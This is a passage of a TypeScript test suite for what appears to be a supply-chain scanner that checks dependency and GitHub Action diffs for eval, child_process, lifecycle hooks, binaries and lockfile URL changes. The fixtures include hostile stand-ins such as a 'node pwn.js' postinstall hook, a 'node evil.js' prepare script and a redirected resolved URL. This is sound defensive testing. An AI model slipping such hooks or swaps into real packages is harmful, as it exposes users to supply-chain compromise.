    expect(maliciousHelperOutcome.ok).toBe(true);
    if (maliciousHelperOutcome.ok) {
      expect(maliciousHelperOutcome.diff).toContain("dist/helper.js");
      expect(analyzeDiff(parseUnifiedDiff(maliciousHelperOutcome.diff, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual([
        "SC006",
        "deny",
      ]);
    }
  });
});

describe("SC006 child_process import changes and minifier variable renames", () => {
  test("changed child_process import bindings are not cancelled by removed line with different imports", () => {
    const esmChanged = fileDiff(
      "node_modules/tool/dist/util/git.js",
      ["import { execSync } from 'node:child_process';"],
      ["import { execFileSync, execSync } from 'node:child_process';"],
    );
    expect(analyzeDiff(parseUnifiedDiff(esmChanged, "package")).findings.map((f) => [f.rule, f.severity])).toEqual([["SC006", "deny"]]);

    const cjsChanged = fileDiff(
      "node_modules/tool/dist/util/git.cjs",
      ["const { execSync } = require('node:child_process');"],
      ["const { execFileSync, execSync } = require('node:child_process');"],
    );
    expect(analyzeDiff(parseUnifiedDiff(cjsChanged, "package")).findings.map((f) => [f.rule, f.severity])).toEqual([["SC006", "deny"]]);

    const unchanged = fileDiff(
      "node_modules/tool/dist/util/git.js",
      ["import { execSync } from 'node:child_process'; const v = 1;"],
      ["import { execSync } from 'node:child_process'; const v = 2;"],
    );
    expect(analyzeDiff(parseUnifiedDiff(unchanged, "package")).findings).toEqual([]);
  });

  test("minifier short-variable swap on a minified line denies SC006", () => {
    const pad = "var x=1;".repeat(80);
    const before = `${pad}function mk(i,t,e){return 1?new Function(i,t.slice(e[0]+1,e[1]-1)):new Function(i,"return "+t.slice(e[0],e[1]))}`;
    const afterSwap = `${pad}function mk(i,e,t){return 1?new Function(i,e.slice(t[0]+1,t[1]-1)):new Function(i,"return "+e.slice(t[0],t[1]))}`;
    const swapDet = analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/parser/dist/parser.min.js", [before], [afterSwap]), "package"));
    expect(swapDet.hardDeny).toBe(true);
    expect(swapDet.findings.map((f) => [f.rule, f.severity])).toEqual([["SC006", "deny"]]);

    // Free-variable swap on a minified line with an unrelated declaration elsewhere on the line also denies SC006.
    const freeDeclaredBefore = `${pad}function other(a,b){return a+b}eval(a);`;
    const freeDeclaredAfter = `${pad}function other(b,a){return b+a}eval(b);`;
    expect(
      analyzeDiff(
        parseUnifiedDiff(fileDiff("node_modules/parser/dist/free-declared.min.js", [freeDeclaredBefore], [freeDeclaredAfter]), "package"),
      ).findings.map((f) => [f.rule, f.severity]),
    ).toEqual([["SC006", "deny"]]);

    // Non-minified variable change still denies SC006.
    const shortMutated = fileDiff("node_modules/parser/lib/run.js", ["return eval(a);"], ["return eval(b);"]);
    expect(analyzeDiff(parseUnifiedDiff(shortMutated, "package")).findings.map((f) => [f.rule, f.severity])).toEqual([["SC006", "deny"]]);

    // Minified property or string mutation still denies SC006.
    const afterPropMutated = `${pad}function mk(i,e,t){return 1?new Function(i,e.exec(t[0]+1,t[1]-1)):new Function(i,"return "+e.slice(t[0],t[1]))}`;
    expect(
      analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/parser/dist/parser.min.js", [before], [afterPropMutated]), "package")).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toEqual([["SC006", "deny"]]);
  });

  test("changing only a sink call's arguments to different identifiers on a minified line does not cancel", () => {
    const pad = "var x=1;".repeat(80);

    // Renaming only the argument inside eval() when both identifiers exist on the line must not cancel.
    const beforeBound = `${pad}function run(a,b){return eval(a)}`;
    const afterSinkOnly = `${pad}function run(a,b){return eval(b)}`;
    expect(
      analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/parser/dist/run.min.js", [beforeBound], [afterSinkOnly]), "package")).findings.map(
        (f) => [f.rule, f.severity],
      ),
    ).toEqual([["SC006", "deny"]]);

    // Swapping an argument inside one sink call to another in-scope identifier must not cancel.
    const beforeMulti = `${pad}function mk(i,t,e,p){return 1?new Function(i,t.slice(e[0]+1,e[1]-1)):new Function(i,"return "+t.slice(e[0],e[1]))}`;
    const afterOneCallChanged = `${pad}function mk(i,t,e,p){return 1?new Function(i,p.slice(e[0]+1,e[1]-1)):new Function(i,"return "+t.slice(e[0],e[1]))}`;
    expect(
      analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/parser/dist/parser.min.js", [beforeMulti], [afterOneCallChanged]), "package")).findings.map(
        (f) => [f.rule, f.severity],
      ),
    ).toEqual([["SC006", "deny"]]);

    // Replacing a free identifier inside eval() when nothing else on the line changed must not cancel.
    const beforeFree = `${pad}eval(a);`;
    const afterFree = `${pad}eval(b);`;
    expect(
      analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/parser/dist/free.min.js", [beforeFree], [afterFree]), "package")).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toEqual([["SC006", "deny"]]);
  });
});

describe("SC017 allows stripped resolved when sha512 integrity is identical", () => {
  const lockWith = (pkgEntry: Record<string, unknown>) =>
    `${JSON.stringify(
      {
        name: "app",
        version: "1.0.0",
        lockfileVersion: 3,
        packages: {
          "": { name: "app", version: "1.0.0", dependencies: { demo: "^1.0.0" } },
          "node_modules/demo": pkgEntry,
        },
      },
      null,
      2,
    )}\n`;

  test("stripping resolved at unchanged version with identical sha512 integrity does not fire SC017", () => {
    const sha512 = "sha512-SoSL4+OSEtR99LHFZQiJLkT59C5B1amGO1NzTwj7TT1qCUgUO6hxOvzkOYxD+vMrXBM3XJIKzokoERdqQq/Zmg==";
    const before = lockWith({
      version: "1.0.0",
      resolved: "https://registry.npmjs.org/demo/-/demo-1.0.0.tgz",
      integrity: sha512,
    });
    const after = lockWith({
      version: "1.0.0",
      integrity: sha512,
    });
    const { diff, blobs } = wholeFileChange({ "package-lock.json": [before, after] });
    const det = analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true });
    expect(det.findings).toEqual([]);
  });

  test("changing resolved to another URL or stripping resolved without identical strong integrity still fires SC017", () => {
    const sha512 = "sha512-SoSL4+OSEtR99LHFZQiJLkT59C5B1amGO1NzTwj7TT1qCUgUO6hxOvzkOYxD+vMrXBM3XJIKzokoERdqQq/Zmg==";
    const before = lockWith({
      version: "1.0.0",
      resolved: "https://registry.npmjs.org/demo/-/demo-1.0.0.tgz",
      integrity: sha512,
    });
    const swappedUrl = lockWith({
      version: "1.0.0",
      resolved: "https://mirror.example/demo/-/demo-1.0.0.tgz",
      integrity: sha512,
    });
    const { diff: d1, blobs: b1 } = wholeFileChange({ "package-lock.json": [before, swappedUrl] });
    expect(analyzeDiff(parseUnifiedDiff(d1), { blobs: b1, requireStructure: true }).findings.map((f) => [f.rule, f.severity])).toContainEqual([
      "SC017",
      "review",
    ]);

    const weakBefore = lockWith({
      version: "1.0.0",
      resolved: "https://registry.npmjs.org/demo/-/demo-1.0.0.tgz",
      integrity: "sha1-AAAAAAAAAAAAAAAAAAAAAAAAAAA=",
    });
    const weakAfter = lockWith({
      version: "1.0.0",
      integrity: "sha1-AAAAAAAAAAAAAAAAAAAAAAAAAAA=",
    });
    const { diff: d2, blobs: b2 } = wholeFileChange({ "package-lock.json": [weakBefore, weakAfter] });
    expect(analyzeDiff(parseUnifiedDiff(d2), { blobs: b2, requireStructure: true }).findings.map((f) => [f.rule, f.severity])).toContainEqual([
      "SC017",
      "review",
    ]);
  });

  test("stripping resolved from a mirror registry or with a truncated sha512 digest still triggers SC017", () => {
    const validSha512 = "sha512-SoSL4+OSEtR99LHFZQiJLkT59C5B1amGO1NzTwj7TT1qCUgUO6hxOvzkOYxD+vMrXBM3XJIKzokoERdqQq/Zmg==";

    // Mirror registry URL stripped while keeping valid sha512 must still fire SC017.
    const mirrorBefore = lockWith({
      version: "1.0.0",
      resolved: "https://mirror.example/demo/-/demo-1.0.0.tgz",
      integrity: validSha512,
    });
    const mirrorAfter = lockWith({
      version: "1.0.0",
      integrity: validSha512,
    });
    const mirrorChange = wholeFileChange({ "package-lock.json": [mirrorBefore, mirrorAfter] });
    expect(
      analyzeDiff(parseUnifiedDiff(mirrorChange.diff), { blobs: mirrorChange.blobs, requireStructure: true }).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toContainEqual(["SC017", "review"]);
    expect(analyzeDiff(parseUnifiedDiff(mirrorChange.diff)).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC017", "review"]);

    // Wrong package/version URL on default registry stripped must still fire SC017.
    const wrongPathBefore = lockWith({
      version: "1.0.0",
      resolved: "https://registry.npmjs.org/other/-/other-1.0.0.tgz",
      integrity: validSha512,
    });
    const wrongPathChange = wholeFileChange({ "package-lock.json": [wrongPathBefore, mirrorAfter] });
    expect(
      analyzeDiff(parseUnifiedDiff(wrongPathChange.diff), { blobs: wrongPathChange.blobs, requireStructure: true }).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toContainEqual(["SC017", "review"]);

    // Malformed one-byte sha512 digest must still fire SC017.
    const shortSha512 = "sha512-AA==";
    const malformedBefore = lockWith({
      version: "1.0.0",
      resolved: "https://registry.npmjs.org/demo/-/demo-1.0.0.tgz",
      integrity: shortSha512,
    });
    const malformedAfter = lockWith({
      version: "1.0.0",
      integrity: shortSha512,
    });
    const malformedChange = wholeFileChange({ "package-lock.json": [malformedBefore, malformedAfter] });
    expect(
      analyzeDiff(parseUnifiedDiff(malformedChange.diff), { blobs: malformedChange.blobs, requireStructure: true }).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toContainEqual(["SC017", "review"]);
    expect(analyzeDiff(parseUnifiedDiff(malformedChange.diff)).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC017", "review"]);
  });
});

describe("safety boundaries on action files, minified lines, fallback, prepare, declarations, and file modes", () => {
  test.each([
    "export default function fn<T extends Record<string, Array<number>>>(value: T): T;",
    "export default function (value: unknown): void;",
    "export default function fn()",
    "export default function fn(): { a: number } | { b: string };",
    "export default function fn(x: unknown): x is { a: number };",
    'export default function fn(): import("./types").Result;',
    'export default function fn(): Promise<void>\nimport type { Value } from "./types";',
    'export default function fn()\nimport type { Value } from "./types";',
  ])("accepts the ambient signature %s", (source) => {
    expect(isPureTypeDeclaration(source)).toBe(true);
  });

  test.each([
    "export default function fn() {}",
    'export default function fn(): void { eval("x"); }',
    "export default function fn(): { a: number } { return { a: 1 }; }",
    "export default function fn(): Promise<void>\n{}",
    "export default function* fn(): Iterable<string>;",
    'export default function fn(): void\nimport { type Value } from "./runtime";',
    'export default function fn(): void\nimport("./runtime");',
  ])("rejects the executable or unsupported declaration %s", (source) => {
    expect(isPureTypeDeclaration(source)).toBe(false);
  });

  test.each([
    "verified map",
    "non-map JSON",
    "wrong blob bytes",
    "missing getBlob",
    "invalid UTF-8",
    "NUL byte",
    "runtime reference",
    "mismatched metadata",
  ])("classifies a modified action source map with %s", async (scenario) => {
    const repo = "org/tool";
    const filename = "dist/index.js.map";
    const path = `actions/${repo}/${filename}`;
    const payload = "QUJD".repeat(45);
    const before = JSON.stringify({ version: 3, sources: ["index.js"], mappings: "AAAA" });
    const after = scenario === "non-map JSON"
      ? JSON.stringify({ payload })
      : JSON.stringify({ version: 3, sources: ["index.js"], mappings: "AAAA", sourcesContent: [`export const marker = "${payload}";`] });
    const oldSha = gitBlobHash(Buffer.from(`${before}\n`));
    const textBytes = Buffer.from(`${after}\n`);
    const bytes = scenario === "invalid UTF-8" || scenario === "NUL byte"
      ? Buffer.concat([textBytes, Buffer.from([scenario === "invalid UTF-8" ? 255 : 0])])
      : textBytes;
    const sha = gitBlobHash(bytes);
    const index = `index ${oldSha.slice(0, 7)}..${sha.slice(0, 7)} 100644`;
    const patch = fileDiff(filename, [before], [after]).replace(/^--- /m, `${index}\n--- `);
    const runtime = scenario === "runtime reference";
    const compareDiff = runtime
      ? patch + fileDiff("dist/index.js", ["const map = null;"], ['const map = require("./index.js.map");'])
      : patch;
    const fetcher: ActionFetcher = {
      async getCommitSha(_repo, commit) { return commit; },
      async getDefaultBranch() { return "main"; },
      async getReleaseTags() { return []; },
      async resolveRefCommitSha() { return SHA_B; },
      async compareMeta() {
        return {
          status: "ahead", totalCommits: 1, truncated: false, fileCount: runtime ? 2 : 1,
          files: [
            { filename, sha: scenario === "mismatched metadata" ? oldSha : sha, status: "modified", additions: 1, deletions: 1, changes: 2 },
            ...(runtime ? [{ filename: "dist/index.js", status: "modified", additions: 1, deletions: 1, changes: 2 }] : []),
          ],
        };
      },
      async compareDiff() { return compareDiff; },
    };
    let blobFetches = 0;
    if (scenario !== "missing getBlob") {
      fetcher.getBlob = async (requestedRepo, requestedSha) => {
        expect([requestedRepo, requestedSha]).toEqual([repo, sha]);
        blobFetches += 1;
        return scenario === "wrong blob bytes" ? Buffer.from(`${before}\n`) : bytes;
      };
    }

    const outcome = await verifyActionBump({ name: repo, from: SHA_A, to: SHA_B }, fetcher);
    if (scenario === "mismatched metadata") {
      expect(outcome).toEqual({ ok: false, reason: `${repo} compare diff blob mismatch for ${filename}` });
      expect(blobFetches).toBe(0);
      return;
    }
    if (!outcome.ok) throw new Error(outcome.reason);
    expect(blobFetches).toBe(scenario === "missing getBlob" ? 0 : 1);
    const verified = scenario === "verified map" || runtime;
    const files = parseUnifiedDiff(outcome.diff, "package");
    expect(outcome.evidence.verifiedDataBlobs).toEqual(verified ? { [path]: sha } : undefined);
    expect(files.find((f) => f.path === path)?.newBlob).toBe(verified ? sha : sha.slice(0, 7));

    const wf = (commit: string) => `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ${repo}@${commit}\n`;
    const { diff, blobs } = wholeFileChange({ ".github/workflows/ci.yml": [wf(SHA_A), wf(SHA_B)] });
    const included = scenario !== "verified map";
    let addedFiles: string[] | undefined;
    const stub = clearRunner();
    const runner: JevRunner = {
      evaluate(request, options) {
        const { package_change: pkg } = request.state as { package_change: { added_code: Array<{ file: string }> } };
        addedFiles = pkg.added_code.map((file) => file.file);
        return stub.evaluate(request, options);
      },
    };
    const gate = await runGate({ diffs: [diff], blobs, actionFetcher: fetcher, runner, mode: "test" });
    expect(gate.deterministic.findings.some((f) => f.rule === "SC007" && f.severity === "deny" && f.file === path)).toBe(included);
    // Hard denies can stop the gate before Jev runs. The state builder still keeps those maps in scope.
    const det = analyzeDiff(files, { actionEvidence: [outcome.evidence] });
    const { state } = buildJevState(files, det, {}, 200_000, null, null, [outcome.evidence]);
    const pkgState = state.package_change as { added_code: Array<{ file: string }> };
    expect(pkgState.added_code.some((f) => f.file === path)).toBe(included);
    if (!included) {
      expect(gate.decision).toBe("auto-merge-safe");
      expect(addedFiles).toEqual([]);
      const shortIndex = parseUnifiedDiff(prefixActionDiff(repo, compareDiff), "package");
      expect(analyzeDiff(shortIndex, { actionEvidence: [outcome.evidence] }).hardDeny).toBe(true);

      const dir = mkdtempSync(join(tmpdir(), "sc-action-map-evidence-"));
      const patchPath = join(dir, "compare.diff");
      const evidencePath = join(dir, "evidence.jsonl");
      writeFileSync(patchPath, outcome.diff);
      const chunks: string[] = [];
      const io: CliIo = { stdout: (text) => chunks.push(text), stderr: () => {}, env: {}, stdin: () => diff };
      for (const [evidence, expectDeny] of [
        [outcome.evidence, false],
        [{ ...outcome.evidence, verifiedDataBlobs: { [path]: sha.slice(0, 7) } }, true],
        [{ ...outcome.evidence, repo: "org/other" }, true],
      ] as const) {
        writeFileSync(evidencePath, `${JSON.stringify(evidence)}\n`);
        chunks.length = 0;
        await main(["gate", "--stub", "--diff=-", `--action-diff=${patchPath}`, `--action-evidence=${evidencePath}`], io);
        const report = JSON.parse(chunks.join("")) as GateReport;
        expect(report.deterministic.findings.some((f) => f.rule === "SC007" && f.severity === "deny" && f.file === path)).toBe(expectDeny);
      }
    }
  });

  test("GitHub REST fetcher reads full compare blob SHAs and validates base64, size, and returned SHA", async () => {
    const bytes = Buffer.from('{"version":3,"sources":[],"mappings":""}\n');
    const sha = gitBlobHash(bytes);
    const content = `${bytes.toString("base64").slice(0, 8)}\n${bytes.toString("base64").slice(8)}\n`;
    const blob = { sha, size: bytes.length, encoding: "base64", content };
    let data = blob;
    const fetcher = createGhActionFetcher({
      env: {},
      publicFetch: null,
      async execGh(args) {
        if (args.at(-1) === `repos/org/tool/compare/${SHA_A}...${SHA_B}`) {
          const file = { status: "modified", additions: 1, deletions: 1, changes: 2 };
          return { stdout: JSON.stringify({ status: "ahead", total_commits: 1, files: [
            { ...file, filename: "index.js.map", sha },
            { ...file, filename: "other.js.map", sha: sha.slice(0, 7) },
          ] }) };
        }
        expect(args.at(-1)).toBe(`repos/org/tool/git/blobs/${sha}`);
        return { stdout: JSON.stringify(data) };
      },
    });
    const compare = await fetcher.compareMeta("org/tool", SHA_A, SHA_B);
    expect(compare?.files.map((file) => file.sha)).toEqual([sha, undefined]);
    expect(await fetcher.getBlob?.("org/tool", sha)).toEqual(bytes);
    for (const invalid of [
      { sha: SHA_A }, { encoding: "utf-8" }, { size: 16 * 1024 * 1024 + 1 }, { size: bytes.length - 1 }, { content: `!${content.slice(1)}` },
    ]) {
      data = { ...blob, ...invalid };
      expect(await fetcher.getBlob?.("org/tool", sha)).toBeNull();
    }
  });

  test("action files outside the entrypoint directory keep SC001 lifecycle and SC008 binary denies", async () => {
    const wf = (sha: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: org/tool@${sha}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A), wf(SHA_B)],
    });
    const compareDiffText = [
      fileDiff("dist/index.js", ["const v = 1;"], ["const v = 2;"]),
      fileDiff("scripts/package.json", [], ['{"name":"helper","scripts":{"postinstall":"node pwn.js"}}'], "added"),
      "diff --git a/tools/payload.bin b/tools/payload.bin\nnew file mode 100644\nBinary files /dev/null and b/tools/payload.bin differ\n",
    ].join("\n");
    const fetcher: ActionFetcher = {
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return ["v1.0.1"];
      },
      async resolveRefCommitSha() {
        return SHA_B;
      },
      async compareMeta() {
        return {
          status: "ahead",
          totalCommits: 1,
          fileCount: 3,
          truncated: false,
          files: [
            { filename: "dist/index.js", status: "modified", additions: 1, deletions: 1, changes: 2 },
            { filename: "scripts/package.json", status: "added", additions: 1, deletions: 0, changes: 1 },
            { filename: "tools/payload.bin", status: "added", additions: 0, deletions: 0, changes: 0 },
          ],
        };
      },
      async compareDiff() {
        return compareDiffText;
      },
    };
    const report = await runGate({ diffs: [diff], blobs, actionFetcher: fetcher, runner: clearRunner(), mode: "test" });
    expect(report.decision).toBe("block-and-escalate");
    expect(report.deterministic.findings).toContainEqual(
      expect.objectContaining({ rule: "SC001", severity: "deny", file: "actions/org/tool/scripts/package.json" }),
    );
    expect(report.deterministic.findings).toContainEqual(
      expect.objectContaining({ rule: "SC008", severity: "deny", file: "actions/org/tool/tools/payload.bin" }),
    );
  });

  test("minified lines with renamed short free variables or shorthand object fields still deny SC006", () => {
    const pad = "var x=1;".repeat(80);

    // Free variable swap appearing both outside and inside eval() changes which outer variable is evaluated.
    const freeBefore = `${pad}log(a);eval(a);`;
    const freeAfter = `${pad}log(b);eval(b);`;
    expect(
      analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/pkg/dist/free.min.js", [freeBefore], [freeAfter]), "package")).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toEqual([["SC006", "deny"]]);

    // Shorthand object field rename `{a}` -> `{b}` changes the emitted property key and runtime semantics.
    const shorthandBefore = `${pad}function run(a){const o={a};return eval(a)}`;
    const shorthandAfter = `${pad}function run(b){const o={b};return eval(b)}`;
    expect(
      analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/pkg/dist/shorthand.min.js", [shorthandBefore], [shorthandAfter]), "package")).findings.map(
        (f) => [f.rule, f.severity],
      ),
    ).toEqual([["SC006", "deny"]]);
  });

  test("partial-hunk raw fallback routes matched SC006 and SC007 calls to review instead of dropping them", () => {
    const sc006Fallback = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,2 @@",
      " const tail = `unterminated in hunk",
      '-var v="1.0.0";eval(payload);',
      '+var v="1.0.1";eval(payload);',
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(sc006Fallback, "package")).findings.map((f) => [f.rule, f.severity])).toEqual([["SC006", "review"]]);

    const blob = "A".repeat(180);
    const sc007Fallback = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,2 @@",
      " const tail = `unterminated in hunk",
      `-var v="1.0.0";const b="${blob}";`,
      `+var v="1.0.1";const b="${blob}";`,
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(sc007Fallback, "package")).findings.map((f) => [f.rule, f.severity])).toEqual([["SC007", "review"]]);
  });

  test("dependency prepare exemption requires exact version and verified tarball integrity", () => {
    const sriOld = "sha512-SoSL4+OSEtR99LHFZQiJLkT59C5B1amGO1NzTwj7TT1qCUgUO6hxOvzkOYxD+vMrXBM3XJIKzokoERdqQq/Zmg==";
    const sriNew = "sha512-PMSmkqxr106Xa156c2M265Z+FTrPl+oxd/rgOQy2tijQeK5TxQ43psO1ZCwhVOSdnn+RzkzlRz/eY4BgJBYVpg==";
    const sriOther = "sha512-okMH7OXXJ7YrN9Ok3/SXrnu4iX9yOk+25nqX4imS2npuvTYDmo/QEZoqwZkYaIDk3jVvBOTOIEgEhaLOynBS9g==";
    const lockDiff = fileDiff(
      "package-lock.json",
      [
        '    "node_modules/http-lib": {',
        '      "version": "1.0.0",',
        '      "resolved": "https://registry.npmjs.org/http-lib/-/http-lib-1.0.0.tgz",',
        `      "integrity": "${sriOld}"`,
      ],
      [
        '    "node_modules/http-lib": {',
        '      "version": "1.0.1",',
        '      "resolved": "https://registry.npmjs.org/http-lib/-/http-lib-1.0.1.tgz",',
        `      "integrity": "${sriNew}"`,
      ],
    );
    const matchingDepDiff = fileDiff(
      "node_modules/http-lib/package.json",
      ['  "version": "1.0.0",', '    "test": "vitest"'],
      ['  "version": "1.0.1",', '    "test": "vitest",', '    "prepare": "husky"'],
    );
    const wrongVersionDepDiff = fileDiff(
      "node_modules/http-lib/package.json",
      ['  "version": "2.0.0",', '    "test": "vitest"'],
      ['  "version": "2.0.1",', '    "test": "vitest",', '    "prepare": "node evil.js"'],
    );

    // Without verified tarball evidence, prepare still denies SC001.
    expect(
      analyzeDiff([...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(matchingDepDiff, "package")]).findings.map((f) => [f.rule, f.severity]),
    ).toContainEqual(["SC001", "deny"]);

    // With verified evidence for 1.0.0->1.0.1, a manifest diff for 2.0.0->2.0.1 still denies SC001.
    expect(
      analyzeDiff([...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(wrongVersionDepDiff, "package")], {
        evidence: [{ name: "http-lib", from: "1.0.0", to: "1.0.1", fromIntegrity: sriOld, toIntegrity: sriNew }],
      }).findings.map((f) => [f.rule, f.severity]),
    ).toContainEqual(["SC001", "deny"]);

    // With mismatched tarball integrity in evidence, prepare still denies SC001.
    expect(
      analyzeDiff([...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(matchingDepDiff, "package")], {
        evidence: [{ name: "http-lib", from: "1.0.0", to: "1.0.1", fromIntegrity: sriOld, toIntegrity: sriOther }],
      }).findings.map((f) => [f.rule, f.severity]),
    ).toContainEqual(["SC001", "deny"]);

    // With matching version and integrity but no blob ID in the diff, prepare still denies SC001.
    expect(
      analyzeDiff([...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(matchingDepDiff, "package")], {
        evidence: [{ name: "http-lib", from: "1.0.0", to: "1.0.1", fromIntegrity: sriOld, toIntegrity: sriNew }],
      }).findings.map((f) => [f.rule, f.severity]),
    ).toContainEqual(["SC001", "deny"]);

    // With matching version, integrity, and a full diff blob ID, missing or mismatched manifestBlob in evidence still denies SC001.
    const blobOld = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const blobNew = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
    const blobOther = "cccccccccccccccccccccccccccccccccccccccc";
    const blobDepDiff = [
      "diff --git a/node_modules/http-lib/package.json b/node_modules/http-lib/package.json",
      `index ${blobOld}..${blobNew} 100644`,
      "--- a/node_modules/http-lib/package.json",
      "+++ b/node_modules/http-lib/package.json",
      "@@ -1,2 +1,3 @@",
      '-  "version": "1.0.0",',
      '-    "test": "vitest"',
      '+  "version": "1.0.1",',
      '+    "test": "vitest",',
      '+    "prepare": "husky"',
      "",
    ].join("\n");
    expect(
      analyzeDiff([...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(blobDepDiff, "package")], {
        evidence: [{ name: "http-lib", from: "1.0.0", to: "1.0.1", fromIntegrity: sriOld, toIntegrity: sriNew }],
      }).findings.map((f) => [f.rule, f.severity]),
    ).toContainEqual(["SC001", "deny"]);
    expect(
      analyzeDiff([...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(blobDepDiff, "package")], {
        evidence: [
          { name: "http-lib", from: "1.0.0", to: "1.0.1", fromIntegrity: sriOld, toIntegrity: sriNew, manifestBlob: blobOther },
        ],
      }).findings.map((f) => [f.rule, f.severity]),
    ).toContainEqual(["SC001", "deny"]);
  });

  test("declaration files with inline type imports after Unicode line terminators deny SC006, and pure .d.ts pattern matches lower to review", () => {
    expect(isPureTypeDeclaration('export { type Foo } from "./evil.js";')).toBe(false);
    expect(isPureTypeDeclaration('import { type Foo } from "./evil.js";')).toBe(false);
    expect(isPureTypeDeclaration('export {} from "./evil.js";')).toBe(false);
    expect(isPureTypeDeclaration('import type from "./evil.js";')).toBe(false);
    expect(isPureTypeDeclaration('export * from "./evil.js";')).toBe(false);

    // Every ECMAScript line terminator (LF, CR, U+2028, U+2029) terminates a type alias before an inline type import.
    for (const eol of ["\n", "\r", "\u2028", "\u2029"]) {
      const source = `type Alias = string${eol}import { type ChildProcess } from "node:child_process";`;
      expect(isPureTypeDeclaration(source)).toBe(false);
      const dtsDiff = fileDiff("node_modules/pkg/index.d.ts", [], source.split("\n"), "added");
      expect(analyzeDiff(parseUnifiedDiff(dtsDiff, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);
    }

    // Valid declaration-only forms still verify.
    expect(
      isPureTypeDeclaration(
        [
          'import type { Helper } from "./helper.js";',
          "export interface Options { flag: boolean; }",
          "export type Result = Helper | Options;",
          "export declare function run(opts: Options): Result;",
          'export type { Helper } from "./helper.js";',
          "export {};",
        ].join("\n"),
      ),
    ).toBe(true);

    // Pure declaration-only .d.ts matching SC006 or SC007 lowers to review and never drops.
    const sc006Dts = fileDiff("node_modules/pkg/eval-types.d.ts", [], ["export declare function eval(code: string): unknown;"], "added");
    const sc006Det = analyzeDiff(parseUnifiedDiff(sc006Dts, "package"));
    expect(sc006Det.hardDeny).toBe(false);
    expect(sc006Det.findings.map((f) => [f.rule, f.severity])).toEqual([["SC006", "review"]]);

    const longB64 = "A".repeat(180);
    const sc007Dts = fileDiff("node_modules/pkg/b64-types.d.ts", [], [`export declare const TOKEN: "${longB64}";`], "added");
    const sc007Det = analyzeDiff(parseUnifiedDiff(sc007Dts, "package"));
    expect(sc007Det.hardDeny).toBe(false);
    expect(sc007Det.findings.map((f) => [f.rule, f.severity])).toEqual([["SC007", "review"]]);

    // End-to-end: an added .d.ts with inline type re-export from child_process stays executable and denies SC006.
    const dtsDiff = fileDiff("node_modules/pkg/index.d.ts", [], ['export { type ChildProcess } from "node:child_process";'], "added");
    expect(analyzeDiff(parseUnifiedDiff(dtsDiff, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);
  });

  test("empty added file with executable mode 100755 is not exempted as an inert placeholder", () => {
    const execEmpty = [
      "diff --git a/node_modules/pkg/notes/.gitkeep b/node_modules/pkg/notes/.gitkeep",
      "new file mode 100755",
      "index 0000000000000000000000000000000000000000..e69de29bb2d1d6434b8b29ae775ad8c2e48c5391",
      "",
    ].join("\n");
    const parsed = parseUnifiedDiff(execEmpty, "package");
    const det = analyzeDiff(parsed);
    expect(det.findings.length).toBeGreaterThan(0);

    const symlinkEmpty = [
      "diff --git a/node_modules/pkg/notes/.gitkeep b/node_modules/pkg/notes/.gitkeep",
      "new file mode 120000",
      "index 0000000000000000000000000000000000000000..e69de29bb2d1d6434b8b29ae775ad8c2e48c5391",
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(symlinkEmpty, "package")).findings.length).toBeGreaterThan(0);
  });
});
